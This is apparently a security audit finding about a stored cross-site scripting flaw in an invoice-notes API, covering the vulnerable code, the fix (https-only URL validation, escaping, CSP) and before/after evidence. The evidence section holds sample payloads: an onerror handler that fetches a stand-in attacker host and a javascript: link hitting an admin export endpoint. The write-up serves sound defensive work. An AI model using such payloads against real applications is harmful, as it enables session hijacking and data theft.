# VULN-04: Stored Cross-Site Scripting (XSS) in Invoice Notes & Missing CSP

- **Severity:** High (CVSS 8.2)
- **CVSS Vector:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N`
- **OWASP Category:** OWASP A03:2021 — Injection (`CWE-79`)
- **Affected Endpoint:** `POST /api/v1/invoices/:id/notes`
- **Status:** Remediated & Verified

---

## 1. What Was Broken

Invoice approval notes stored raw HTML and unvalidated `referenceUrl` values on the server, while the frontend rendered note content using `dangerouslySetInnerHTML` and bound `referenceUrl` directly to `<a href={...}>`. In addition, Express omitted a `Content-Security-Policy` response header.

**Affected Baseline (`vulnerable-app/routes.vulnerable.ts`):**

```typescript
const { noteHtml, referenceUrl } = req.body;
saveNote(req.params.id, noteHtml, referenceUrl);
return res.json({ renderedHtml: noteHtml, referenceUrl });
```

---

## 2. Why It Mattered

- **Account takeover of finance admins:** Any malicious script stored in an invoice note executed in the browser session of every administrator who reviewed the invoice.
- **Executable `javascript:` hyperlinks:** Clicking a crafted reference link executed arbitrary JavaScript inside the authenticated origin.
- **No defense-in-depth:** Missing `Content-Security-Policy` headers allowed inline scripts and event handlers (`onerror`, `onload`) to run unrestricted.

---

## 3. What Was Changed

1. **Removed raw HTML rendering:** Replaced `dangerouslySetInnerHTML` with React's safe auto-escaped text binding (`{invoice.note}`).
2. **Strict URL protocol validation:** Validated `referenceUrl` via Zod to permit only `https://` URLs (`SafeHttpsUrlSchema`).
3. **HTML entity escaping & security headers:** Added `escapeHtml()` for non-React contexts and enforced `Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'` plus `X-Content-Type-Options: nosniff`.

**Remediated Implementation (`server/security.ts`):**

```typescript
export const SafeHttpsUrlSchema = z.string().trim().refine((val) => {
  if (!val) return true;
  try {
    return new URL(val).protocol === 'https:';
  } catch {
    return false;
  }
}, { message: 'referenceUrl must use the https:// protocol.' });
```

---

## 4. Before / After Evidence

### Before Remediation (Executable Payload Stored)

**Request:**
```json
{
  "note": "<img src=x onerror=\"fetch('https://evil.test/steal')\">Urgent payment approval",
  "referenceUrl": "javascript:fetch(\"/api/v1/admin/export\")"
}
```

**Response (`200 OK`, missing CSP header):**
```json
{
  "mode": "vulnerable",
  "storedNote": "<img src=x onerror=\"fetch('https://evil.test/steal')\">Urgent payment approval",
  "referenceUrl": "javascript:fetch(\"/api/v1/admin/export\")",
  "scriptExecutionRisk": true
}
```

### After Remediation (Verified Blocked)

**Response (`400 Bad Request` with `Content-Security-Policy` header):**
```json
{
  "mode": "remediated",
  "error": "referenceUrl must use the https:// protocol.",
  "escapedNotePreview": "&lt;img src=x onerror=&quot;fetch(&#39;https://evil.test/steal&#39;)&quot;&gt;Urgent payment approval"
}
```
